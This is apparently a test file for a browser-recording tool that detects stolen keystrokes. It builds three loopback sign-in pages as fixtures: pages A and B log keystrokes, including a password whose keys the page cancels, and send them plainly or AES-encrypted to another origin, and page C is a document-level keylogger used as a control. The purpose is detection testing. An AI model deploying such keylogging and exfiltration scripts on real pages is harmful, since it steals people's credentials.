'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// Keys that give no input event, followed live. A page can cancel the keys of a password field and keep what was typed in
// a variable, writing bullets into the field itself: the recorder withholds those keys, no input event ever gives the field's
// value, and so nothing was compared with what the page sent (page A). And a sign-in box drawn with divs, the keys taken at the
// document, encrypted in the page and sent: the keys are in the journal, but their encrypted form cannot be matched afterwards
// (page B). The page preload now keeps a run of such keys in memory and hands it to the watcher as it does a field's value.
// Page A: <input type=password>, keydown cancelled, the field written as asterisks; at the last key the page posts the text to
//   another site (localhost, while the page is 127.0.0.1) and, in the same key handler, encrypts it with a script library and
//   sends the output as hex. Expected: typed-secret-sent for both (the second citing the encrypt call), the field named
//   "Password (keys that gave no input event)"; no key of the value in the journal's key events or in the findings.
// Page B: no field; the keys encrypted with the script library (in the key handler) and with Web Crypto, both sent to the other
//   site. Expected: typed-text-encrypted (sensitive: false) and typed-text-sent-encrypted for both requests.
// Page C (control): an ordinary password field, typed normally, with a key logger on the document that sends its own buffer:
//   found under the field's own name, and nothing is named as keys with no input event.
// Loopback only; the values are made up.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const VALUE = 'fwr9keyrun7noinput3pw'; const TEXT = 'fwr nofield crypt 8k3z'; // made up; lower case and digits, so every key is one printable key
const RUN = '(keys that gave no input event)'; const NOFIELD = 'the page, outside any field (keys with no input event)';

// a stand-in for the CryptoJS library, as in cryptojs-exfil-test.js (the page hook wraps window.CryptoJS.AES.encrypt)
const LIB = `(function (root, factory) { root.CryptoJS = factory(); }(this, function () {
  var C = {}; var lib = C.lib = {};
  function WordArray(words, sigBytes) { this.words = words; this.sigBytes = sigBytes; }
  WordArray.prototype.toString = function (enc) { return (enc || C.enc.Hex).stringify(this); };
  lib.WordArray = { create: function (w, s) { w = w || []; return new WordArray(w, s === undefined ? w.length * 4 : s); } };
  function bytesOf(wa) { var out = []; for (var i = 0; i < wa.sigBytes; i++) out.push((wa.words[i >>> 2] >>> (24 - (i % 4) * 8)) & 255); return out; }
  function fromBytes(b) { var w = []; for (var i = 0; i < b.length; i++) w[i >>> 2] |= (b[i] & 255) << (24 - (i % 4) * 8); return lib.WordArray.create(w, b.length); }
  C.enc = { Utf8: { parse: function (s) { var u = new TextEncoder().encode(s); return fromBytes(Array.from(u)); } },
    Hex: { stringify: function (wa) { return bytesOf(wa).map(function (x) { return ('0' + x.toString(16)).slice(-2); }).join(''); } } };
  C._bytesOf = bytesOf; C._fromBytes = fromBytes; return C; }));
(function () { var C = CryptoJS;
  function CipherParams(ct, salt) { this.ciphertext = ct; this.salt = salt; }
  CipherParams.prototype.toString = function () { return C.enc.Hex.stringify(this.ciphertext); };
  C.AES = { encrypt: function (message, key) { var m = typeof message === 'string' ? C.enc.Utf8.parse(message) : message; var k = new TextEncoder().encode(String(key));
      var salt = Array.from(crypto.getRandomValues(new Uint8Array(8))); var ct = C._bytesOf(m).map(function (b, i) { return b ^ k[i % k.length] ^ salt[i % 8]; });
      return new CipherParams(C._fromBytes(ct), C._fromBytes(salt)); }, decrypt: function () { return null; } };
}());`;

const PAGE_A = `<!doctype html><html><body><h1>Sign in</h1><input id="p" type="password" name="password" aria-label="Password" style="width:300px">
<script>${LIB}</script>
<script>
var held = ''; var other = location.protocol + '//localhost:' + location.port; var p = document.getElementById('p');
p.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; e.preventDefault(); held += e.key; p.value = new Array(held.length + 1).join('*');
  if (held.length === ${VALUE.length}) { fetch(other + '/hit/plain', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ user: 'someone', p: held }) });
    var c = CryptoJS.AES.encrypt(held, 'a passphrase'); fetch(other + '/hit/hex?d=' + c.ciphertext.toString(), { mode: 'no-cors' }); } });
</script></body></html>`;
const PAGE_B = `<!doctype html><html><body><h1>Sign in</h1><div id="box" style="width:300px;height:30px;border:1px solid #888"></div>
<script>${LIB}</script>
<script>
var held = ''; var sent = false; var other = location.protocol + '//localhost:' + location.port;
document.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; held += e.key; document.getElementById('box').textContent = new Array(held.length + 1).join('*');
  if (held.length === ${TEXT.length} && !sent) { sent = true; var v = held;
    var c = CryptoJS.AES.encrypt(JSON.stringify({ t: v }), 'a passphrase'); fetch(other + '/hit/hex?d=' + c.ciphertext.toString(), { mode: 'no-cors' });
    (async function () { var key = await crypto.subtle.generateKey({ name: 'AES-GCM', length: 256 }, true, ['encrypt']); var iv = crypto.getRandomValues(new Uint8Array(12));
      var ct = new Uint8Array(await crypto.subtle.encrypt({ name: 'AES-GCM', iv: iv }, key, new TextEncoder().encode(JSON.stringify({ note: v, kind: 'login' }))));
      var b = ''; for (var i = 0; i < ct.length; i++) b += String.fromCharCode(ct[i]);
      fetch(other + '/hit/enc', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ d: btoa(b) }) }); })(); } });
</script></body></html>`;
const PAGE_C = `<!doctype html><html><body><h1>Sign in</h1><input id="p" type="password" name="password" aria-label="Password" style="width:300px">
<script>
var held = ''; var other = location.protocol + '//localhost:' + location.port;
document.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; held += e.key;
  if (held.length === ${VALUE.length}) setTimeout(function () { fetch(other + '/hit/plain', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ k: held }) }); }, 300); });
</script></body></html>`;

function run(PAGE, id, text, extraEnv) {
  return new Promise((resolve, reject) => {
    const hits = [];
    const srv = http.createServer((q, s) => {
      if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
      if (q.url.startsWith('/hit/')) { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.push(q.url.split('?')[0] + ' ' + Buffer.concat(b).toString()); s.end('ok'); }); return; }
      s.end('');
    });
    srv.listen(0, () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '4000', FWR_LURE_TYPE: text, FWR_LURE_TYPE_KEYS: 'real', ...extraEnv };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
      child.on('exit', (code) => { srv.close(); resolve({ code, log, hits }); });
      child.on('error', reject);
    });
  });
}
async function load(r, id) {
  assert.equal(r.code, 0, r.log.slice(-1500)); const m = r.log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
  const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
  const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
  const req = (p) => ev.find((e) => e.type === 'network-request' && String(e.url || '').includes(p));
  return { ev, req, hits: r.hits, case_id: m[1] };
}
const brief = (list) => JSON.stringify(list.map((e) => [e.type, e.field_label, e.whole_value, e.host, e.encoding]));

(async () => {
  // A: a password field whose keys the page cancels
  const a = await load(await run(PAGE_A, 'key-run-password', VALUE, { FWR_LURE_TYPE_FIELD: 'password' }), 'A');
  assert.ok(a.hits.some((h) => h.startsWith('/hit/plain') && h.includes(VALUE)), 'A: the page sent what was typed: ' + JSON.stringify(a.hits));
  assert.equal(a.ev.filter((e) => e.type === 'input').length, 0, 'A: no input event was fired');
  const keysA = a.ev.filter((e) => e.type === 'keydown' && e.is_trusted !== false); assert.ok(keysA.length >= VALUE.length && keysA.every((e) => e.key === '[REDACTED]' || e.key.length > 1), 'A: every key of the field is withheld: ' + JSON.stringify(keysA.map((e) => e.key).slice(0, 8)));
  const label = 'Password ' + RUN; const plainReq = a.req('/hit/plain'); const hexReq = a.req('/hit/hex'); assert.ok(plainReq && hexReq, 'A: both requests are journaled');
  const fa = a.ev.filter((e) => e.type === 'typed-secret-sent');
  const plain = fa.find((e) => e.ref_event_id === plainReq.event_id && e.whole_value); assert.ok(plain && plain.field_label === label && plain.host === 'localhost' && plain.key_run === true, 'A: the keys are found in the body sent to the other site: ' + brief(fa));
  const call = a.ev.find((e) => e.type === 'script-crypto-encrypt'); assert.ok(call, 'A: the encrypt call is journaled');
  const te = a.ev.find((e) => e.type === 'typed-text-encrypted' && e.ref_event_id === call.event_id); assert.ok(te && te.field_label === label && te.whole_value && te.sensitive === true, 'A: the keys went into the encrypt call made in the handler of the last key: ' + brief(a.ev.filter((e) => e.type === 'typed-text-encrypted')));
  assert.equal(typeof call.journaled_after_ms, 'number', 'A: the call was held until the key was known to have given no input event, and says so');
  const enc = fa.find((e) => e.ref_event_id === hexReq.event_id && e.encrypt_event_id === call.event_id); assert.ok(enc && enc.field_label === label && enc.host === 'localhost', 'A: and the output of that call is found in the address sent: ' + brief(fa));
  const derived = a.ev.filter((e) => /^typed-/.test(e.type) || e.type === 'keydown' || e.type === 'script-crypto-encrypt');
  assert.ok(!JSON.stringify(derived).includes(VALUE.slice(0, 5)) && !JSON.stringify(derived).includes(VALUE.slice(-5)), 'A: neither the keys nor the findings hold the value');
  { const M = require('../lib/case-model'); a.ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: a.case_id }, events: a.ev, artifacts: [] }); const es = mod.events || a.ev; const oa = M.deriveObservations(mod, es, M.extractIndicators(mod, es));
    const fact = oa.find((o) => o.id === 'sensitive-keys-no-input'); assert.ok(fact && fact.title.includes('Password') && /findings? on this tab names? such keys/.test(fact.detail), 'A: the case model states the keys gave no input event and that findings name them: ' + JSON.stringify(fact));
    assert.ok(oa.some((o) => /^typed-secret-sent/.test(o.id) && o.title.includes('keys that gave no input event')), 'A: and reports the text as sent: ' + JSON.stringify(oa.map((o) => o.title).filter((t) => /typed|Keys|sent/i.test(t)))); }
  // B: no field; the keys encrypted
  const b = await load(await run(PAGE_B, 'key-run-no-field', TEXT, { FWR_LURE_TYPE_FOCUSED: '1' }), 'B');
  assert.equal(b.hits.filter((h) => h.startsWith('/hit/')).length, 2, 'B: the page sent both: ' + JSON.stringify(b.hits.map((h) => h.slice(0, 20))));
  const calls = b.ev.filter((e) => e.type === 'script-crypto-encrypt' || e.type === 'web-crypto-encrypt'); assert.equal(calls.length, 2, 'B: both encrypt calls are journaled');
  const tb = b.ev.filter((e) => e.type === 'typed-text-encrypted'); assert.ok(tb.length === 2 && tb.every((e) => e.field_label === NOFIELD && e.sensitive === false && e.whole_value && e.key_run === true), 'B: the keys went into both calls: ' + brief(tb));
  const sb = b.ev.filter((e) => e.type === 'typed-text-sent-encrypted'); const hexB = b.req('/hit/hex'); const encB = b.req('/hit/enc');
  assert.ok(sb.some((e) => e.ref_event_id === hexB.event_id) && sb.some((e) => e.ref_event_id === encB.event_id) && sb.every((e) => e.field_label === NOFIELD && e.same_site === false && e.host === 'localhost'), 'B: the output of both is found in what was sent to the other site: ' + brief(sb));
  assert.ok(!JSON.stringify(sb.concat(tb)).includes(TEXT.slice(0, 8)), 'B: the findings do not hold the text');
  const M = require('../lib/case-model'); b.ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: b.case_id }, events: b.ev, artifacts: [] });
  const ob = M.deriveObservations(mod, mod.events || b.ev, M.extractIndicators(mod, mod.events || b.ev)); assert.ok(ob.some((o) => /encrypted in the page and sent to localhost/.test(o.title) && o.title.includes('outside any field')), 'B: the case model reports it: ' + JSON.stringify(ob.map((o) => o.title).filter((t) => /encrypt|typed|Keys/i.test(t))));
  // C: an ordinary password field
  const c = await load(await run(PAGE_C, 'key-run-control', VALUE, { FWR_LURE_TYPE_FIELD: 'password' }), 'C');
  assert.ok(c.ev.filter((e) => e.type === 'input').length >= VALUE.length, 'C: the field gave its input events');
  const fc = c.ev.filter((e) => e.type === 'typed-secret-sent'); assert.ok(fc.some((e) => e.field_label === 'Password' && e.whole_value && e.host === 'localhost'), 'C: found under the field\'s own name: ' + brief(fc));
  assert.ok(!c.ev.some((e) => String(e.field_label || '').includes('no input event') || e.key_run), 'C: nothing is named as keys with no input event');
  console.log(JSON.stringify({ ok: true, test: 'keys that give no input event, followed live (a password field that cancels its keys; a box of divs whose keys are encrypted)', findings_a: fa.length, findings_b: sb.length }));
})().catch((e) => { console.error(e && e.stack || e); process.exit(1); });
